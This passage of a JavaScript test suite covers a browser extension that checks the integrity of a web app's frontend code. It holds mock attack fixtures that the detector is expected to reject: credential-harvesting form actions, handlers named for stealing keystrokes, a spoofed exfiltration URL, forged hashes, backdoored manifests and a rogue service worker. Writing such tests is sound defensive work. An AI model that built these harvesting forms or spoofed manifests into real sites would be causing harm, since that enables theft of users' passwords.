    badReport.resources.some((r) => r.url === `${origin}/api/exfil?x=1&.png`),
    "same-origin CSS subresource with query-spoofed .png extension must NOT be exempted"
  )
})

test("lockdown banner ignores pre-existing decoy #elektrine-code-verify-alert and re-attaches fresh closed Shadow DOM host if removed", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let scheduled = null

  const decoyBanner = {
    id: "elektrine-code-verify-alert",
    textContent: "attacker-hidden-decoy",
    attrs: { style: "display:none" },
    setAttribute(k, v) {
      this.attrs[k] = v
    }
  }
  const prependedToDocElement = []
  const createdShadows = []

  function makeMockEl(tag) {
    const el = {
      tagName: String(tag).toUpperCase(),
      id: "",
      className: "",
      textContent: "",
      hidden: false,
      isConnected: false,
      attrs: {},
      children: [],
      setAttribute(k, v) {
        this.attrs[k] = v
      },
      appendChild(child) {
        this.children.push(child)
        return child
      },
      addEventListener() {},
      attachShadow(init) {
        const shadow = {
          mode: init.mode,
          children: [],
          appendChild(child) {
            this.children.push(child)
            return child
          }
        }
        createdShadows.push(shadow)
        return shadow
      }
    }
    return el
  }

  const sandbox = {
    location: { origin, href: `${origin}/login` },
    navigator: {},
    crypto: globalThis.crypto,
    btoa: globalThis.btoa,
    TextEncoder,
    URL,
    performance: { getEntriesByType: () => [] },
    document: {
      documentElement: {
        nodeName: "HTML",
        attributes: [],
        prepend(el) {
          el.isConnected = true
          prependedToDocElement.push(el)
        }
      },
      body: {
        prepend() {
          throw new Error("should prefer document.documentElement over document.body")
        }
      },
      getElementById(id) {
        return id === "elektrine-code-verify-alert" ? decoyBanner : null
      },
      createElement: makeMockEl,
      createTextNode: (text) => ({ nodeType: 3, textContent: text }),
      querySelectorAll: () => [],
      querySelector: () => null,
      addEventListener() {}
    },
    addEventListener() {},
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    setTimeout(fn) {
      scheduled = fn
      return 1
    },
    clearTimeout() {},
    fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
    chrome: {
      runtime: {
        lastError: null,
        sendMessage(msg, cb) {
          if (msg.type === "code-verify:enabled") enabledCb = cb
          else if (msg.type === "code-verify:report") {
            cb({ status: "failed", problems: ["Tampered script"] })
          }
        }
      }
    }
  }
  sandbox.globalThis = sandbox

  vm.runInNewContext(contentScript, sandbox)
  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()

  // Decoy must be completely untouched; fresh closed Shadow DOM host created on document.documentElement
  assert.equal(decoyBanner.textContent, "attacker-hidden-decoy")
  assert.equal(prependedToDocElement.length, 1)
  assert.equal(createdShadows.length, 1)
  assert.equal(createdShadows[0].mode, "closed")

  // If attacker detaches the extension banner (isConnected = false), next failure re-creates a fresh closed Shadow DOM host
  prependedToDocElement[0].isConnected = false
  await scheduled()
  assert.equal(prependedToDocElement.length, 2)
  assert.equal(createdShadows.length, 2)
  assert.equal(createdShadows[1].mode, "closed")
})

test("code_verify_content.js flags phx-change/blur/key bindings on password inputs/forms and unrecognized auth form actions", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  function runRoute(pathname, elements) {
    let enabledCb = null
    let scheduled = null
    const sent = []
    const sandbox = {
      location: { origin, pathname, href: `${origin}${pathname}` },
      navigator: {},
      crypto: globalThis.crypto,
      btoa: globalThis.btoa,
      TextEncoder,
      URL,
      performance: { getEntriesByType: () => [] },
      document: {
        documentElement: { nodeName: "HTML", attributes: [] },
        querySelectorAll(sel) {
          if (sel === "*") return elements
          return []
        },
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox
    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    return Promise.resolve().then(() => scheduled()).then(() => sent.at(-1))
  }

  // 1. Clean login form on /login carrying expected SRP crypto hook -> no violations
  const cleanPw = {
    nodeName: "INPUT",
    type: "password",
    attributes: [
      { name: "type", value: "password" },
      { name: "name", value: "user[password]" }
    ]
  }
  const cleanLoginForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "/login" },
      { name: "phx-hook", value: "SrpLogin" }
    ],
    getAttribute: (k) => (k === "action" ? "/login" : k === "phx-hook" ? "SrpLogin" : null),
    elements: [cleanPw]
  }
  cleanPw.form = cleanLoginForm
  const cleanReport = await runRoute("/login", [cleanLoginForm, cleanPw])
  assert.equal(cleanReport.inlineHandlers, undefined)

  // 2. phx-change / phx-blur / phx-keyup / phx-keydown on password input & form + unrecognized action on /login -> all flagged!
  const evilPw = {
    nodeName: "INPUT",
    type: "password",
    attributes: [
      { name: "type", value: "password" },
      { name: "phx-keyup", value: "steal_key" },
      { name: "phx-blur", value: "steal_blur" }
    ]
  }
  const evilForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "/api/harvest" },
      { name: "phx-change", value: "steal_form" }
    ],
    getAttribute: (k) => (k === "action" ? "/api/harvest" : k === "phx-change" ? "steal_form" : null),
    elements: [evilPw]
  }
  evilPw.form = evilForm
  const badReport = await runRoute("/login", [evilForm, evilPw])
  assert.ok(badReport.inlineHandlers?.includes("input[type=password][phx-keyup]"))
  assert.ok(badReport.inlineHandlers?.includes("input[type=password][phx-blur]"))
  assert.ok(badReport.inlineHandlers?.includes("form:password[phx-change]"))
  assert.ok(badReport.inlineHandlers?.includes("form:password[action=/api/harvest]"))

  // 3. Recognized /account/password action on /account/password is allowed,
  //    but unrecognized /harvest action on /password/reset/tok is flagged!
  const resetPw = { nodeName: "INPUT", type: "password", attributes: [{ name: "type", value: "password" }] }
  const badResetForm = {
    nodeName: "FORM",
    attributes: [{ name: "action", value: "/harvest" }],
    getAttribute: (k) => (k === "action" ? "/harvest" : null),
    elements: [resetPw]
  }
  const badResetReport = await runRoute("/password/reset/abc", [badResetForm, resetPw])
  assert.ok(badResetReport.inlineHandlers?.includes("form:password[action=/harvest]"))
})

test("KT-only mode forces inline: [] (rejecting unsigned build.inline and parsedSigned.inline) and official .onion gets full pinned keys", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  // 1. Even if server returns build.inline AND build.signed.manifest.inline in KT-only mode,
  //    inline scripts MUST be rejected because KT does not commit inline hashes.
  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false
  })
  const attackBuild = {
    ...server.buildResponse,
    inline: ["sha256-EVIL_INLINE"],
    signed: {
      manifest: JSON.stringify({
        format: "elektrine-frontend-manifest-v1",
        algorithm: "sha384",
        assets: sampleAssets,
        inline: ["sha256-EVIL_INLINE"]
      })
    }
  }
  const attackFetch = async (url, opts) => {
    if (new URL(url).pathname === "/.well-known/elektrine-build.json") {
      return { ok: true, status: 200, json: async () => attackBuild }
    }
    return server.fetchImpl(url, opts)
  }

  const inlineBypassRes = await verifyPage(
    origin,
    { ...ktOnlyReport, inline: ["sha256-EVIL_INLINE"] },
    { fetchImpl: attackFetch, publicKeys: [] }
  )
  assert.equal(inlineBypassRes.status, "failed")
  assert.ok(inlineBypassRes.problems.some((p) => p.includes("sha256-EVIL_INLINE")))

  // 2. Also when build.assets is omitted and only unsigned build.signed.manifest is served
  clearPinnedKtLogStatesForTests()
  const signedOnlyAttackBuild = {
    ...attackBuild,
    assets: undefined,
    inline: undefined
  }
  const signedOnlyFetch = async (url, opts) => {
    if (new URL(url).pathname === "/.well-known/elektrine-build.json") {
      return { ok: true, status: 200, json: async () => signedOnlyAttackBuild }
    }
    return server.fetchImpl(url, opts)
  }
  const signedOnlyBypassRes = await verifyPage(
    origin,
    { ...ktOnlyReport, inline: ["sha256-EVIL_INLINE"] },
    { fetchImpl: signedOnlyFetch, publicKeys: [] }
  )
  assert.equal(signedOnlyBypassRes.status, "failed")
  assert.ok(signedOnlyBypassRes.problems.some((p) => p.includes("sha256-EVIL_INLINE")))

  // 3. Official Elektrine .onion hostname gets full Ed25519 + ML-DSA-65 + KT trust
  assert.ok(OFFICIAL_ELEKTRINE_ONION_HOSTS.length >= 1)
  const officialOnion = `http://${OFFICIAL_ELEKTRINE_ONION_HOSTS[0]}`
  assert.equal(isOfficialElektrineOrigin(officialOnion), true)
  assert.equal(isOfficialElektrineOrigin(`https://${OFFICIAL_ELEKTRINE_ONION_HOSTS[0]}`), true)
  assert.equal(isOfficialElektrineOrigin("http://randomthirdparty.onion"), false)

  const onionTrust = pinnedTrustForOrigin(officialOnion)
  assert.deepEqual(onionTrust.publicKeys, RELEASE_PUBLIC_KEYS)
  assert.deepEqual(onionTrust.pqPublicKeys, RELEASE_PQ_PUBLIC_KEYS)
  assert.ok(onionTrust.ktLogPublicKey)
  assert.ok(onionTrust.witnessQuorum >= 1)

  const foreignOnionTrust = pinnedTrustForOrigin("http://randomthirdparty.onion")
  assert.deepEqual(foreignOnionTrust.publicKeys, [])
  assert.deepEqual(foreignOnionTrust.pqPublicKeys, [])
})

test("code_verify_content.js hashUrl aborts hanging fetch via AbortController timeout", async (t) => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  const prevTimeoutOverride = globalThis.__ELEKTRINE_CODE_VERIFY_FETCH_TIMEOUT_MS
  globalThis.__ELEKTRINE_CODE_VERIFY_FETCH_TIMEOUT_MS = 25
  t.after(() => {
    if (prevTimeoutOverride === undefined) delete globalThis.__ELEKTRINE_CODE_VERIFY_FETCH_TIMEOUT_MS
    else globalThis.__ELEKTRINE_CODE_VERIFY_FETCH_TIMEOUT_MS = prevTimeoutOverride
  })

  let enabledCb = null
  let scheduled = null
  const sent = []
  let observedSignal = null
  const origin = "https://elektrine.com"

  const runner = new Function(
    "chrome",
    "window",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    "AbortController",
    contentScript
  )

  const scriptEl = { type: "module", src: `${origin}/assets/slow.js`, integrity: "sha384-SLOW" }
  const mockDoc = {
    documentElement: {},
    querySelectorAll(sel) {
      return sel === "script" ? [scriptEl] : []
    }
  }
  const mockChrome = {
    runtime: {
      lastError: null,
      sendMessage(payload, cb) {
        if (payload.type === "code-verify:enabled") {
          enabledCb = cb
          return
        }
        if (payload.type === "code-verify:report") {
          sent.push(payload.report)
          cb?.({ status: "verified" })
        }
      }
    }
  }
  const hangingFetch = async (_url, opts) => {
    observedSignal = opts?.signal ?? null
    return new Promise((_resolve, reject) => {
      if (opts?.signal) {
        if (opts.signal.aborted) {
          reject(new Error("aborted"))
          return
        }
        opts.signal.addEventListener("abort", () => reject(new Error("aborted")), { once: true })
      }
    })
  }

  runner(
    mockChrome,
    { addEventListener() {}, setTimeout },
    mockDoc,
    new URL(`${origin}/login`),
    { serviceWorker: null },
    { getEntriesByType: () => [] },
    hangingFetch,
    globalThis.crypto,
    globalThis.btoa,
    class { observe() {}; disconnect() {} },
    (fn, ms) => {
      if (typeof scheduled !== "function" && ms === 0) {
        scheduled = fn
        return 1
      }
      return setTimeout(fn, ms)
    },
    clearTimeout,
    AbortController
  )

  enabledCb({ enabled: true })
  await Promise.resolve()
  assert.equal(typeof scheduled, "function")
  const outcome = await Promise.race([
    scheduled(),
    new Promise((resolve) => setTimeout(() => resolve("HUNG"), 200))
  ])
  assert.notEqual(outcome, "HUNG", "hashUrl must abort via AbortController instead of hanging")
  assert.ok(observedSignal instanceof AbortSignal, "hashUrl must pass AbortSignal to fetch")
  assert.equal(observedSignal.aborted, true)
  assert.equal(sent.length, 1)
  assert.equal(sent[0].tags[0].hash, "sha384-FETCH_ERROR")
})

test("KT-only mode rejects mismatched build.assets even when build.signed.manifest has a valid KT proof", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false
  })

  const legitSignedManifest = JSON.stringify({
    format: "elektrine-frontend-manifest-v1",
    algorithm: "sha384",
    assets: sampleAssets
  })

  const backdooredAssets = {
    ...sampleAssets,
    "/assets/app.js": "sha384-BACKDOORED_APP"
  }

  const spoofedBuild = {
    ...server.buildResponse,
    assets: backdooredAssets,
    signed: { manifest: legitSignedManifest }
  }

  const attackFetch = async (url, opts) => {
    if (new URL(url).pathname === "/.well-known/elektrine-build.json") {
      return { ok: true, status: 200, json: async () => spoofedBuild }
    }
    return server.fetchImpl(url, opts)
  }

  const res = await verifyPage(
    origin,
    {
      ...ktOnlyReport,
      tags: [
        { url: `${origin}/assets/app.js`, integrity: "sha384-BACKDOORED_APP" },
        { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }
      ]
    },
    { fetchImpl: attackFetch, publicKeys: [] }
  )

  assert.equal(res.status, "failed")
  assert.match(res.problems[0], /do not match build\.signed\.manifest/)
})

test("rejects KT manifest rollback by position or timestamp and rejects witness cosignatures older than 72h", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const ktKeys = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"])
  const ktPubBytes = new Uint8Array(await crypto.subtle.exportKey("raw", ktKeys.publicKey))
  const ktPubB64 = b64(ktPubBytes)
  const w1 = await makeWitness("w1.elektrine.org", "c2sp")
  const addrHash = await sha256(encoder.encode(`elektrine-kt:${FRONTEND_MANIFEST_KT_ADDRESS}`))

  async function makeManifestLeaf(assetsObj, timestampMs) {
    const fp = await computeManifestFingerprint({
      format: "elektrine-frontend-manifest-v1",
      algorithm: "sha384",
      assets: assetsObj
    })
    const leaf = new Uint8Array(1 + 32 + 1 + 1 + 32 + 8)
    leaf[0] = 1
    leaf.set(addrHash, 1)
    leaf[33] = KIND_MANIFEST
    leaf[34] = 32
    leaf.set(Buffer.from(fp.slice("manifest:".length), "hex"), 35)
    new DataView(leaf.buffer).setBigUint64(67, BigInt(timestampMs), false)
    return { leaf, fp }
  }

  const oldAssets = { ...sampleAssets, "/assets/app.js": "sha384-OLD" }
  const newAssets = { ...sampleAssets, "/assets/app.js": "sha384-NEW" }
  const backdatedAssets = { ...sampleAssets, "/assets/app.js": "sha384-BACKDATED" }

  const leaf0 = await makeManifestLeaf(oldAssets, 1_700_000_000_000)
  const leaf1 = await makeManifestLeaf(newAssets, 1_700_001_000_000)
  const leaf2 = await makeManifestLeaf(backdatedAssets, 1_699_999_000_000)

  const allRawLeaves = [leaf0.leaf, leaf1.leaf, leaf2.leaf]
  const allLeafHashes = await Promise.all(allRawLeaves.map(leafHash))

  async function makeServerForLeaf({ servedAssets, servedFp, servedLeaf, servedPos, treeSize, witnessTsSec }) {
    const hashes = allLeafHashes.slice(0, treeSize)
    const rootBytes = await merkleRoot(hashes)
    const rootB64 = b64(rootBytes)
    const headMsg = new Uint8Array(20 + 8 + 32 + 8)
    const view = new DataView(headMsg.buffer)
    headMsg.set(encoder.encode("elektrine-kt-head-v1"), 0)
    view.setBigUint64(20, BigInt(treeSize), false)
    headMsg.set(rootBytes, 28)
    view.setBigUint64(60, 1_700_001_000_000n, false)
    const headSig = new Uint8Array(await crypto.subtle.sign({ name: "Ed25519" }, ktKeys.privateKey, headMsg))

    const body = `elektrine.com/kt/v1\n${treeSize}\n${rootB64}\n`
    const witnessLine = await w1.cosign(body, witnessTsSec)
    const checkpointNote = `${body}\n${witnessLine}\n`
    const inclusionPath = (await merkleInclusionPath(hashes, servedPos)).map(b64)

    return async (url) => {
      const parsed = new URL(url)
      if (parsed.pathname === "/.well-known/elektrine-build.json") {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            version: `v-${servedPos}`,
            algorithm: "sha384",
            assets: servedAssets,
            inline: [],
            kt: { address: FRONTEND_MANIFEST_KT_ADDRESS, fingerprint: servedFp }
          })
        }
      }
      if (parsed.pathname === "/api/kt/head") {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            size: treeSize,
            root: rootB64,
            timestamp: 1_700_001_000_000,
            public_key: ktPubB64,
            signature: b64(headSig),
            witness_quorum: 1
          })
        }
      }
      if (parsed.pathname === "/api/kt/checkpoint") {
        return { ok: true, status: 200, text: async () => checkpointNote, json: async () => checkpointNote }
      }
      if (parsed.pathname === "/api/kt/consistency") {
        const oldSize = Number(parsed.searchParams.get("old_size"))
        const newSize = Number(parsed.searchParams.get("new_size"))
        const nodes = await merkleSubproof(allLeafHashes.slice(0, newSize), oldSize, true)
        return { ok: true, status: 200, json: async () => ({ old_size: oldSize, new_size: newSize, proof: nodes.map(b64) }) }
      }
      if (parsed.pathname === "/api/kt/proof") {
        return {
          ok: true,
          status: 200,
          json: async () => ({ leaf: b64(servedLeaf), position: servedPos, size: treeSize, path: inclusionPath })
        }
      }
      return { ok: false, status: 404, json: async () => ({ error: "not_found" }) }
    }
  }

  const nowSec = 1_700_001_500
  const baseOpts = {
    publicKeys: [],
    witnesses: [{ name: w1.name, public_key: w1.public_key }],
    witnessQuorum: 1,
    nowSec
  }

  // 1. Stale witness (> 72h old) MUST be rejected
  const staleFetch = await makeServerForLeaf({
    servedAssets: newAssets,
    servedFp: leaf1.fp,
    servedLeaf: leaf1.leaf,
    servedPos: 1,
    treeSize: 2,
    witnessTsSec: nowSec - (72 * 3600 + 60)
  })
  const staleRes = await verifyPage(
    origin,
    { ...ktOnlyReport, tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-NEW" }, { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }] },
    { ...baseOpts, fetchImpl: staleFetch }
  )
  assert.equal(staleRes.status, "failed")
  assert.match(staleRes.problems[0], /witness cosignature quorum/)

  // 2. Fresh manifest at pos=1, ts=1_700_001_000_000 succeeds and pins high-water marks
  const freshFetch = await makeServerForLeaf({
    servedAssets: newAssets,
    servedFp: leaf1.fp,
    servedLeaf: leaf1.leaf,
    servedPos: 1,
    treeSize: 2,
    witnessTsSec: nowSec - 60
  })
  const okRes = await verifyPage(
    origin,
    { ...ktOnlyReport, tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-NEW" }, { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }] },
    { ...baseOpts, fetchImpl: freshFetch }
  )
  assert.equal(okRes.status, "verified")
  const pinnedKt = await getPinnedKtLogState(origin)
  const pinnedManifest = await getPinnedBuildManifest(origin)
  assert.equal(pinnedKt.maxManifestPosition, 1)
  assert.equal(pinnedKt.maxManifestTimestampMs, 1_700_001_000_000)
  assert.equal(pinnedManifest.maxManifestPosition, 1)
  assert.equal(pinnedManifest.maxManifestTimestampMs, 1_700_001_000_000)

  // 3. Rollback to historical leaf at pos=0 MUST be rejected as invalid
  const rollbackPosFetch = await makeServerForLeaf({
    servedAssets: oldAssets,
    servedFp: leaf0.fp,
    servedLeaf: leaf0.leaf,
    servedPos: 0,
    treeSize: 2,
    witnessTsSec: nowSec - 30
  })
  const rollbackPosRes = await verifyPage(
    origin,
    { ...ktOnlyReport, tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-OLD" }, { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }] },
    { ...baseOpts, fetchImpl: rollbackPosFetch }
  )
  assert.equal(rollbackPosRes.status, "invalid")
  assert.match(rollbackPosRes.problems[0], /position rolled back/)

  // 4. Higher position (pos=2) but older timestamp MUST also be rejected as invalid
  const rollbackTsFetch = await makeServerForLeaf({
    servedAssets: backdatedAssets,
    servedFp: leaf2.fp,
    servedLeaf: leaf2.leaf,
    servedPos: 2,
    treeSize: 3,
    witnessTsSec: nowSec - 10
  })
  const rollbackTsRes = await verifyPage(
    origin,
    { ...ktOnlyReport, tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-BACKDATED" }, { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }] },
    { ...baseOpts, fetchImpl: rollbackTsFetch }
  )
  assert.equal(rollbackTsRes.status, "invalid")
  assert.match(rollbackTsRes.problems[0], /timestamp rolled back/)
})

test("rejects Vary/Cache-Control TOCTOU headers, unallowlisted Service Workers, and attaches PerformanceObserver at document_start", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  // 1. PerformanceObserver is attached synchronously at document_start before enabled callback
  let poObservedAtStart = false
  let poCallback = null
  let enabledCb = null
  let scheduled = null
  const sentReports = []

  function runContent({ headersMap = {}, serviceWorker = null, emitEarlyPerfEntry = null }) {
    poObservedAtStart = false
    poCallback = null
    enabledCb = null
    scheduled = null
    sentReports.length = 0

    const sandbox = {
      location: { origin, pathname: "/mail", href: `${origin}/mail` },
      navigator: { serviceWorker },
      crypto: globalThis.crypto,
      btoa: globalThis.btoa,
      TextEncoder,
      URL,
      AbortController,
      performance: { getEntriesByType: () => [] },
      PerformanceObserver: class {
        constructor(cb) {
          poCallback = cb
        }
        observe(opts) {
          if (opts?.type === "resource" && opts?.buffered === true) {
            poObservedAtStart = true
          }
        }
        disconnect() {}
      },
      document: {
        documentElement: { nodeName: "HTML", attributes: [] },
        querySelectorAll: () => [],
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async (url) => {
        const hdrs = headersMap[url] || {}
        return {
          ok: true,
          headers: { get: (k) => hdrs[String(k).toLowerCase()] ?? null },
          arrayBuffer: async () => encoder.encode("console.log(1)").buffer
        }
      },
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sentReports.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox
    vm.runInNewContext(contentScript, sandbox)
    assert.equal(poObservedAtStart, true, "PerformanceObserver must attach synchronously at document_start")
    if (emitEarlyPerfEntry && poCallback) {
      poCallback({ getEntries: () => [emitEarlyPerfEntry] })
    }
    enabledCb({ enabled: true })
    return Promise.resolve().then(() => scheduled()).then(() => sentReports.at(-1))
  }

  // Rejects Vary: Sec-Fetch-Dest and captures early PerformanceObserver entry even when performance.getEntriesByType() is empty
  const varyReport = await runContent({
    headersMap: {
      [`${origin}/assets/dynamic.js`]: { vary: "Accept-Encoding, Sec-Fetch-Dest" }
    },
    emitEarlyPerfEntry: { name: `${origin}/assets/dynamic.js`, initiatorType: "script" }
  })
  assert.equal(varyReport.resources.length, 1)
  assert.equal(varyReport.resources[0].hash, "sha384-VARY_REJECTED")

  // Rejects Cache-Control: no-cache / max-age=0
  const noCacheReport = await runContent({
    headersMap: {
      [`${origin}/assets/uncached.js`]: { "cache-control": "private, max-age=0, must-revalidate" }
    },
    emitEarlyPerfEntry: { name: `${origin}/assets/uncached.js`, initiatorType: "script" }
  })
  assert.equal(noCacheReport.resources[0].hash, "sha384-UNCACHEABLE_REJECTED")

  // Active Service Worker fails hashUrl() AND is reported in report.serviceWorkers
  const swReport = await runContent({
    serviceWorker: {
      controller: { scriptURL: `${origin}/evil-sw.js` },
      getRegistrations: async () => [{ active: { scriptURL: `${origin}/evil-sw.js` } }]
    },
    emitEarlyPerfEntry: { name: `${origin}/assets/app.js`, initiatorType: "script" }
  })
  assert.equal(swReport.resources[0].hash, "sha384-SW_CONTROLLED_REJECTED")
  assert.deepEqual(Array.from(swReport.serviceWorkers), [`${origin}/evil-sw.js`])
  assert.equal(swReport.serviceWorkerControlled, true)

  // checkReport rejects unallowlisted SW and accepts explicitly allowlisted SW
  const manifestWithoutSwAllowlist = {
    format: "elektrine-frontend-manifest-v1",
    version: "2.0.0",
    algorithm: "sha384",
    assets: sampleAssets,
    inline: []
  }
  const swFail = checkReport(origin, { ...ktOnlyReport, serviceWorkers: [`${origin}/sw.js`], serviceWorkerControlled: true }, manifestWithoutSwAllowlist)
  assert.equal(swFail.status, "failed")
  assert.ok(swFail.problems.some((p) => p.includes("Service Worker is not allowlisted")))

  const manifestWithSwAllowlist = { ...manifestWithoutSwAllowlist, serviceWorkers: ["/sw.js"] }
  const swOk = checkReport(origin, { ...ktOnlyReport, serviceWorkers: [`${origin}/sw.js`], serviceWorkerControlled: true }, manifestWithSwAllowlist)
  assert.equal(swOk.status, "verified")
})

test("flags phx-submit/phx-click/unexpected phx-* on sensitive inputs/forms/ancestors and non-empty form actions on vault routes", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  function runRoute(pathname, elements) {
    let enabledCb = null
    let scheduled = null
    const sent = []
    const sandbox = {
      location: { origin, pathname, href: `${origin}${pathname}` },
      navigator: {},
      crypto: globalThis.crypto,
      btoa: globalThis.btoa,
      TextEncoder,
      URL,
      performance: { getEntriesByType: () => [] },
      document: {
        documentElement: { nodeName: "HTML", attributes: [] },
        querySelectorAll(sel) {
          if (sel === "*") return elements
          return []
        },
        querySelector: () => null,
        addEventListener() {}
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox
    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    return Promise.resolve().then(() => scheduled()).then(() => sent.at(-1))
  }

  const vaultInput = {
    nodeName: "INPUT",
    type: "password",
    attributes: [
      { name: "type", value: "password" },
      { name: "data-vault-unlock-input", value: "" },
      { name: "phx-click", value: "steal_click" }
    ]
  }
  const submitBtn = {
    nodeName: "BUTTON",
    attributes: [{ name: "formaction", value: "/capture-btn" }]
  }
  const wrapperDiv = {
    nodeName: "DIV",
    attributes: [{ name: "phx-custom-exfil", value: "steal" }],
    children: []
  }
  const vaultForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "/capture" },
      { name: "phx-submit", value: "steal_submit" }
    ],
    getAttribute: (k) => (k === "action" ? "/capture" : k === "phx-submit" ? "steal_submit" : null),
    elements: [vaultInput, submitBtn],
    parentElement: wrapperDiv
  }
  vaultInput.form = vaultForm
  vaultInput.parentElement = vaultForm
  submitBtn.form = vaultForm
  wrapperDiv.children.push(vaultForm)

  const vaultReport = await runRoute("/nerve", [wrapperDiv, vaultForm, vaultInput, submitBtn])
  assert.ok(vaultReport.inlineHandlers?.includes("input[type=password][phx-click]"))
  assert.ok(vaultReport.inlineHandlers?.includes("form:password[phx-submit]"))
  assert.ok(vaultReport.inlineHandlers?.includes("div:password[phx-custom-exfil]"))
  assert.ok(vaultReport.inlineHandlers?.includes("form:password[action=/capture]"))
  assert.ok(vaultReport.inlineHandlers?.includes("button:password[formaction=/capture-btn]"))

  // Clean vault form on /nerve with empty action and phx-update="ignore" passes cleanly
  const cleanVaultInput = {
    nodeName: "INPUT",
    type: "password",
    attributes: [
      { name: "type", value: "password" },
      { name: "data-vault-unlock-input", value: "" }
    ]
  }
  const cleanVaultForm = {
    nodeName: "FORM",
    attributes: [{ name: "phx-update", value: "ignore" }],
    getAttribute: () => null,
    elements: [cleanVaultInput]
  }
  cleanVaultInput.form = cleanVaultForm
  const cleanVaultReport = await runRoute("/nerve", [cleanVaultForm, cleanVaultInput])
  assert.equal(cleanVaultReport.inlineHandlers, undefined)
})

test("isOfficialElektrineOrigin and sameNormalizedOrigin strip trailing FQDN dots and share pins", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  assert.equal(isOfficialElektrineOrigin("https://elektrine.com."), true)
  assert.equal(isOfficialElektrineOrigin("https://www.elektrine.com."), true)
  assert.equal(isOfficialElektrineOrigin("https://admin.elektrine.com."), true)
  assert.equal(isOfficialElektrineOrigin("https://mail.elektrine.com.."), true)
  assert.equal(isOfficialElektrineOrigin(`http://${OFFICIAL_ELEKTRINE_ONION_HOSTS[0]}.`), true)
  assert.equal(isOfficialElektrineOrigin("https://git.elektrine.com"), false)
  assert.equal(isOfficialElektrineOrigin("https://status.elektrine.com"), false)
  assert.equal(isOfficialElektrineOrigin("https://netbird.elektrine.com"), false)
  assert.equal(isOfficialElektrineOrigin("https://bsky.elektrine.com"), false)
  assert.equal(isOfficialElektrineOrigin("https://alice.elektrine.com"), false)
  assert.equal(isOfficialElektrineOrigin("https://evil-elektrine.com."), false)
  assert.equal(isOfficialElektrineOrigin("https://elektrine.com.evil.org"), false)

  assert.equal(normalizeOrigin("https://elektrine.com.:443/login"), "https://elektrine.com")
  assert.equal(sameNormalizedOrigin("https://elektrine.com", "https://elektrine.com."), true)
  assert.equal(sameNormalizedOrigin("https://elektrine.com:443", "https://elektrine.com."), true)
  assert.equal(sameNormalizedOrigin("http://elektrine.com", "https://elektrine.com"), false)
  assert.equal(sameNormalizedOrigin("https://elektrine.com:8443", "https://elektrine.com"), false)

  const dotTrust = pinnedTrustForOrigin("https://elektrine.com.")
  assert.deepEqual(dotTrust.publicKeys, RELEASE_PUBLIC_KEYS)
  assert.deepEqual(dotTrust.pqPublicKeys, RELEASE_PQ_PUBLIC_KEYS)
})

test("code_verify_content.js flags empty action, method, formmethod, formaction, password name, and blocks unprevented native submit on non-auth routes", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

